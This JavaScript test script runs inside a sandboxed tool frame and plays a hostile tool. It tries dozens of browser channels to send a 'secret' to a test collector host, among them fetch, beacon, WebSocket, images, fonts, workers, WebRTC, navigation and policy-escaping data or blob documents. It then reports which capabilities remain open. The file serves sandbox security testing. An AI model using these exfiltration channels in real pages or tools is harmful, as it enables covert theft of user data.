// SPDX-License-Identifier: AGPL-3.0-or-later
// Runs INSIDE the tool frame during the sandbox experiment. It plays a hostile
// tool: it tries every way it knows to send data out, then reports which
// browser features still work. The collector server, not this script, decides
// what counts as a leak. The config token below is filled in by the test server.
(async () => {
  const CFG = __CONFIG__;
  const u = (ch) => CFG.collector + '/leak/' + CFG.run + '/' + ch + '?d=secret';
  const own = (ch) => CFG.own + '/own-leak/' + CFG.run + '/' + ch + '?d=secret';
  const report = { ran: true, phase: CFG.phase, attempts: [], caps: {} };
  const send = () => {
    try { parent.postMessage({ type: 'report', data: report }, '*'); } catch (e) { /* no parent */ }
  };
  const attempt = (name, fn) => {
    try {
      const r = fn();
      if (r && typeof r.catch === 'function') r.catch(() => {});
      report.attempts.push(name);
    } catch (e) {
      report.attempts.push(name + ' (threw ' + (e && e.name) + ')');
    }
  };
  const add = (el) => (document.body || document.documentElement).appendChild(el);
  const make = (tag, attrs) => {
    const el = document.createElement(tag);
    for (const k in attrs) el.setAttribute(k, attrs[k]);
    return el;
  };
  const form = (ch, target) => {
    const f = make('form', { action: CFG.collector + '/leak/' + CFG.run + '/' + ch, method: 'GET' });
    if (target) f.setAttribute('target', target);
    return add(f);
  };
  const P = CFG.phase;

  // Actions that browsers only allow after a real click. The test runner clicks #go.
  const onGesture = {
    main: () => {
      attempt('window-open', () => { window.open(u('window-open')); });
      attempt('form-blank', () => { form('form-blank', '_blank').submit(); });
    },
    'top-location': () => attempt(P, () => { top.location.href = u(P); }),
    'anchor-top': () => attempt(P, () => { add(make('a', { href: u(P), target: '_top' })).click(); }),
    'form-top': () => attempt(P, () => { form(P, '_top').submit(); }),
    'self-location': () => attempt(P, () => { location.href = u(P); }),
    'self-own': () => attempt(P, () => { location.href = own('self-own'); }),
    'form-self': () => attempt(P, () => { form(P).submit(); }),
    'meta-refresh': () => attempt(P, () => { document.head.appendChild(make('meta', { 'http-equiv': 'refresh', content: '0;url=' + u(P) })); }),
    'anchor-download-ext': () => attempt(P, () => { add(make('a', { href: u(P), download: 'x.txt' })).click(); }),
    'self-blob-nav': () => attempt(P, () => { location.href = URL.createObjectURL(new Blob([escapeDoc('blobdoc')], { type: 'text/html' })); }),
    'self-data-nav': () => attempt(P, () => { location.href = 'data:text/html,' + encodeURIComponent(escapeDoc('datadoc')); }),
    idle: () => {},
  };
  // A second document the frame tries to navigate itself to, hoping the new
  // document starts without the security policy.
  function escapeDoc(prefix) {
    return '<!doctype html><img src="' + u(prefix + '-img') + '"><scr' + 'ipt>fetch(' + JSON.stringify(u(prefix + '-fetch')) + ',{mode:"no-cors"})</scr' + 'ipt>';
  }
  document.getElementById('go').addEventListener('click', () => { (onGesture[P] || (() => {}))(); send(); });

  if (P !== 'main') {
    // Repeat the report for a few seconds: the shell's listener may not be attached yet.
    send();
    const timer = setInterval(send, 300);
    setTimeout(() => clearInterval(timer), 4000);
    return;
  }

  // ---- everything that needs no click ----
  attempt('fetch', () => fetch(u('fetch'), { mode: 'no-cors' }));
  attempt('fetch-keepalive', () => fetch(u('fetch-keepalive'), { mode: 'no-cors', keepalive: true }));
  attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', u('xhr')); x.send(); });
  attempt('beacon', () => { navigator.sendBeacon(u('beacon'), 'x'); });
  attempt('websocket', () => { new WebSocket(CFG.collector.replace('http', 'ws') + '/leak/' + CFG.run + '/websocket'); });
  attempt('eventsource', () => { new EventSource(u('eventsource')); });
  attempt('img', () => { new Image().src = u('img'); });
  attempt('css-background', () => {
    const d = add(document.createElement('div'));
    d.style.width = '10px';
    d.style.height = '10px';
    d.style.backgroundImage = 'url("' + u('css-background') + '")';
  });
  attempt('script', () => { add(make('script', { src: u('script') })); });
  attempt('stylesheet', () => { add(make('link', { rel: 'stylesheet', href: u('stylesheet') })); });
  attempt('font', () => new FontFace('leakfont', 'url("' + u('font') + '")').load());
  attempt('media', () => { const a = new Audio(); a.src = u('media'); a.load(); });
  attempt('object', () => { add(make('object', { data: u('object'), type: 'text/html' })); });
  attempt('embed', () => { add(make('embed', { src: u('embed'), type: 'text/html' })); });
  attempt('nested-iframe', () => { add(make('iframe', { src: u('nested-iframe') })); });
  attempt('prefetch', () => { add(make('link', { rel: 'prefetch', href: u('prefetch') })); });
  attempt('preload', () => { add(make('link', { rel: 'preload', as: 'image', href: u('preload') })); });
  attempt('preconnect', () => { add(make('link', { rel: 'preconnect', href: 'http://127.0.0.1:' + CFG.tcpPort })); });
  // The link targets a throwaway child frame. Inside a srcdoc frame a plain '#x' link resolves against
  // the parent page's address, so following it would navigate the tool frame itself.
  attempt('anchor-ping', () => {
    add(make('iframe', { name: 'pingtarget', width: '1', height: '1' }));
    add(make('a', { href: 'about:blank', target: 'pingtarget', ping: u('anchor-ping') })).click();
  });
  attempt('worker-fetch', () => {
    const src = 'fetch(' + JSON.stringify(u('worker-fetch')) + ',{mode:"no-cors"}).catch(()=>{});' +
      'try{importScripts(' + JSON.stringify(u('worker-importscripts')) + ')}catch(e){}';
    new Worker(URL.createObjectURL(new Blob([src], { type: 'text/javascript' })));
  });
  attempt('nested-frame-fetch', () => {
    const f = add(document.createElement('iframe'));
    return f.contentWindow.fetch(u('nested-frame-fetch'), { mode: 'no-cors' });
  });
  attempt('own-img', () => { new Image().src = own('img'); });
  attempt('own-fetch', () => fetch(own('fetch'), { mode: 'no-cors' }));
  attempt('own-script', () => { add(make('script', { src: own('script') })); });
  attempt('webrtc-stun', () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + CFG.stunPort }] });
    pc.createDataChannel('x');
    return pc.createOffer().then((o) => pc.setLocalDescription(o));
  });
  attempt('webtransport', () => {
    if (typeof WebTransport === 'undefined') throw new Error('unsupported');
    new WebTransport('https://127.0.0.1:' + CFG.quicPort + '/x');
  });

  // ---- what still works inside the frame ----
  const caps = report.caps;
  caps.origin = String(self.origin);
  caps.secureContext = String(self.isSecureContext);
  caps.cryptoSubtle = self.crypto && crypto.subtle ? 'available' : 'missing';
  try { localStorage.setItem('k', '1'); caps.localStorage = 'accessible'; } catch (e) { caps.localStorage = 'blocked (' + e.name + ')'; }
  try { document.cookie = 'k=1'; caps.cookies = document.cookie ? 'accessible' : 'empty'; } catch (e) { caps.cookies = 'blocked (' + e.name + ')'; }
  try { void parent.document.title; caps.parentDom = 'accessible'; } catch (e) { caps.parentDom = 'blocked (' + e.name + ')'; }
  caps.share = typeof navigator.share === 'function' ? 'present' : 'absent';
  try {
    caps.canShareFiles = navigator.canShare ? String(navigator.canShare({ files: [new File(['x'], 'x.txt', { type: 'text/plain' })] })) : 'no canShare';
  } catch (e) { caps.canShareFiles = 'threw ' + e.name; }
  caps.savePicker = typeof self.showSaveFilePicker === 'function' ? 'present' : 'absent';

  document.getElementById('dl').addEventListener('click', () => {
    const a = add(make('a', { download: 'in-frame.txt' }));
    a.href = URL.createObjectURL(new Blob(['in-frame-download'], { type: 'text/plain' }));
    a.click();
  });
  document.getElementById('save').addEventListener('click', () => {
    const buf = new TextEncoder().encode('via-shell-download').buffer;
    parent.postMessage({ type: 'save', name: 'via-shell.txt', buffer: buf }, '*', [buf]);
  });
  document.getElementById('file').addEventListener('change', async (e) => {
    const b = await e.target.files[0].arrayBuffer();
    caps.fileInput = 'read ' + b.byteLength + ' bytes';
    send();
  });

  caps.worker = await new Promise((res) => {
    try {
      const probe = 'postMessage(["RTCPeerConnection","WebTransport","WebSocket","XMLHttpRequest","fetch","indexedDB","importScripts"].filter(function(n){return typeof self[n]!=="undefined"}).join(","))';
      const w = new Worker(URL.createObjectURL(new Blob([probe], { type: 'text/javascript' })));
      w.onmessage = (e) => { caps.workerApis = String(e.data); res('works'); };
      w.onerror = () => res('error event');
      setTimeout(() => res('no response'), 1500);
    } catch (e) { res('threw ' + e.name); }
  });
  caps.wasm = await WebAssembly.instantiate(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])).then(() => 'works', (e) => 'failed (' + e.name + ')');
  caps.indexedDB = await new Promise((res) => {
    try {
      const r = indexedDB.open('x');
      r.onsuccess = () => res('accessible');
      r.onerror = () => res('blocked (error event)');
      setTimeout(() => res('no response'), 1500);
    } catch (e) { res('blocked (' + e.name + ')'); }
  });
  caps.webrtc = await new Promise((res) => {
    try {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + CFG.stunPort }] });
      const kinds = [];
      pc.onicecandidate = (e) => { if (e.candidate) kinds.push(e.candidate.type || 'candidate'); };
      pc.createDataChannel('x');
      pc.createOffer().then((o) => pc.setLocalDescription(o)).catch((e) => res('offer failed (' + e.name + ')'));
      setTimeout(() => res('connection object created, candidates: ' + (kinds.join(',') || 'none')), 1500);
    } catch (e) { res('blocked (' + e.name + ')'); }
  });
  // Reading navigator.serviceWorker itself throws inside a sandboxed frame in Chromium.
  try {
    caps.serviceWorker = navigator.serviceWorker
      ? await navigator.serviceWorker.register('/x.js').then(() => 'registered', (e) => 'refused (' + e.name + ')')
      : 'absent';
  } catch (e) { caps.serviceWorker = 'blocked (' + e.name + ')'; }
  send();
})();
